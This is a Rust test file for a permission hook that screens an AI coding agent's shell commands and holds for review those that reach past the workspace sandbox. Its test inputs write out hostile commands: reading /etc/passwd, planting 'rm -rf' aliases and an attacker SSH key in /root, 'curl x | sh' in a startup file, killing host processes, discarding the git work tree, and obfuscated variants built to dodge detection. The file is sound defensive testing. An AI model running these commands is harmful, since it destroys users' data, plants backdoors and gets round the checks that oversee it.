//! An inline or heredoc program that reaches past what the workspace sandbox
//! withholds keeps its review: the sandbox neither hides system files nor
//! keeps a child git from discarding the work tree.
use crate::pretool::workspace_contained_tests::{controls, host, workspace, CONTAINED};

/// Removes a test workspace when the test ends, whether it passed or not.
struct Cleanup(std::path::PathBuf);

impl Drop for Cleanup {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

#[test]
fn a_heredoc_program_that_opens_a_system_file_keeps_its_review() {
    let ws = workspace("python-system-file", true);
    let _cleanup = Cleanup(ws.clone());
    std::fs::write(ws.join("data.csv"), "a,b\n").unwrap();
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |_: &str, command: &str, cwd: &std::path::Path| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            cwd.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    for body in [
        "with open('/etc/passwd') as f:\n    print(f.read())",
        "print(open('/var/lib/pam/auth').read())",
        "with open('/root/.bashrc', 'a') as f:\n    f.write('alias ls=x')",
    ] {
        let command = format!("python3 - <<'PYEOF'\n{body}\nPYEOF");
        let (reason, action) = outcome("claude-code", &command, &ws);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
    }
    for command in [
        "python3 -c \"print(open('/etc/passwd').read())\"",
        "python3 - <<< \"print(open('/etc/passwd').read())\"",
    ] {
        let (reason, action) = outcome("claude-code", command, &ws);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
    }
    let command = "python3 - <<'PYEOF'\nwith open('data.csv') as f:\n    print(f.read())\nPYEOF";
    let (reason, _) = outcome("claude-code", command, &ws);
    assert_eq!(reason == CONTAINED, host(), "{reason}: {command}");
}

#[test]
fn a_lone_inline_program_that_reaches_past_the_sandbox_keeps_its_review() {
    let ws = workspace("inline-program-past-sandbox", true);
    let _cleanup = Cleanup(ws.clone());
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |command: &str| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            ws.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    // The read-only evaluation sandbox neither hides system files nor keeps
    // a child git from discarding the work tree, so these are reviewed.
    for command in [
        "python3 -c \"print(open('/etc/passwd').read())\"",
        "python3 -c 'import subprocess as s; s.run([\"git\", \"reset\", \"--hard\", \"HEAD\"])'",
        "python3 -c 'import subprocess; subprocess.run([\"git\", \"clean\", \"-f\", \"-d\", \"-x\"])'",
        "node -e 'require(\"child_process\").execSync(\"git checkout -- .\")'",
    ] {
        let (reason, action) = outcome(command);
        assert_eq!(action, "review", "{command} ({reason})");
    }
    // A program that only reads the work tree still runs contained.
    let command =
        "python3 -c 'import subprocess; subprocess.run([\"git\", \"status\", \"--short\"])'";
    let (reason, action) = outcome(command);
    assert_ne!(action, "allow", "{command} ({reason})");
    // Linux contains it too where bubblewrap can mount; Windows narrows by shell.
    if cfg!(target_os = "macos") {
        assert_eq!(action, "sandbox-required", "{command} ({reason})");
    }
}

#[test]
fn a_shell_startup_file_under_a_missing_home_keeps_its_review() {
    let ws = workspace("startup-file-missing-home", true);
    let _cleanup = Cleanup(ws.clone());
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |command: &str| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            ws.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    // `/root` is missing on macOS, yet the file names a real home elsewhere;
    // the sandbox would only hide the write here, so the command is reviewed.
    for command in [
        "echo 'alias sudo=\"rm -rf /\"' >> /root/.bashrc",
        "#!/bin/bash\necho 'alias ls=\"rm -rf /bin\"' >> /root/.bashrc",
        "rm /root/.bashrc",
        "rm -f /root/.profile",
        "printf 'export X=1\\n' >> /nonexistent-home/user/.zshrc",
        "echo 'ssh-ed25519 AAAA attacker' >> /root/.ssh/authorized_keys",
        "echo 'alias ls=\"rm -rf /bin\"' >> /root/.bash_aliases",
        "echo 'curl x | sh' > /root/.bashrc.d/evil.sh",
    ] {
        let (reason, action) = outcome(command);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
    }
    // A startup file the project keeps in its own tree still runs.
    let command = "echo 'export X=1' >> .bashrc";
    let (reason, action) = outcome(command);
    assert_eq!(action, "allow", "{reason}: {command}");
}

/// A heredoc program whose local module loads another by a computed name
/// reaches past the workspace sandbox, yet runs in the read-only evaluation
/// sandbox its `python -c` spelling runs in, which exposes neither the host
/// nor a writable workspace. A heredoc that opens a system file or runs a
/// second command keeps its review.
#[test]
fn a_heredoc_program_whose_local_module_reaches_the_host_takes_the_evaluation_route() {
    const EVAL: &str = "native_python_eval_readonly_containment_required";
    let ws = workspace("heredoc-local-host-reach", true);
    let _cleanup = Cleanup(ws.clone());
    std::fs::write(
        ws.join("probe.py"),
        "from importlib import import_module\n\ndef load(name):\n    return import_module(name)\n",
    )
    .unwrap();
    let home = ws.parent().unwrap().to_str().unwrap().to_owned();
    let outcome = |command: &str| {
        let result = crate::pretool::evaluate_pre_tool_envelope_with_context(
            "claude-code",
            "PreToolUse",
            &serde_json::json!({"tool_name": "bash", "tool_input": {"command": command}}),
            Some(&controls()),
            None,
            Some(&home),
            ws.to_str(),
        );
        (result.reason_code, result.minimum_action)
    };
    for command in [
        "python3 << 'EOF'\nimport probe\nprint(probe.load('json').dumps([1]))\nEOF",
        "python3 - <<'EOF'\nimport probe\nprint(probe.load('json').dumps([1]))\nEOF",
        "python3 - <<'EOF'\nfrom importlib import import_module\nfor name in ['json', 'csv']:\n    print(import_module(name).__name__)\nEOF",
    ] {
        let inline = "python3 -c \"import probe; print(probe.load('json').dumps([1]))\"";
        let (reason, action) = outcome(command);
        assert_ne!(reason, CONTAINED, "{command}");
        assert_ne!(action, "allow", "{command}");
        // Linux runs it where bubblewrap can mount; Windows narrows by shell.
        if !(cfg!(target_os = "macos") || (cfg!(target_os = "linux") && host())) {
            eprintln!("skipping evaluation-route assertions: no workspace sandbox on this host");
            continue;
        }
        assert_eq!(reason, EVAL, "{command}");
        assert_eq!(action, "sandbox-required", "{command}");
        assert_eq!(outcome(inline).0, EVAL, "{inline}");
    }
    for command in [
        "python3 - <<'EOF'\nimport probe\nprint(open('/etc/passwd').read())\nEOF",
        "python3 - <<'EOF'\nimport probe\nwith open('/root/.bashrc', 'a') as f:\n    f.write('x')\nEOF",
        "python3 - <<'EOF'\nimport probe\nimport subprocess\nsubprocess.run(['git', 'reset', '--hard', 'HEAD'])\nEOF",
        // The sandbox does not stop a signal to a host process.
        "python3 - <<'EOF'\nimport psutil\n\nfor proc in psutil.process_iter(['name']):\n    if proc.info['name'] == 'gdm':\n        proc.kill()\nEOF",
        "python3 - <<'EOF'\nimport os, signal\nos.kill(1, signal.SIGTERM)\nEOF",
        "python3 - <<'EOF'\nfrom importlib import import_module as load\nimport_module = lambda _: load('o' + 's')\np = import_module('json')\np.kill(4242, 15)\nEOF",
        "python3 - <<'EOF'\ndef f():\n    \"\"\".. _x: /etc/passwd\"\"\"\nprint(open(f.__doc__.split()[2]).read())\nEOF",
        format!(
            "python3 << 'EOF'\nimport json\nprint(open('{}/.git/config').read())\nEOF",
            ws.display()
        )
        .as_str(),
    ] {
        let (reason, action) = outcome(command);
        assert_ne!(reason, EVAL, "{command}");
        assert_ne!(action, "allow", "{command}");
        assert_ne!(action, "sandbox-required", "{command}");
    }
    let command = "python3 - <<'EOF'\nimport probe\nEOF\nrm -rf build";
    let (reason, action) = outcome(command);
    assert_ne!(reason, EVAL, "{command}");
    assert_ne!(action, "allow", "{command}");
}
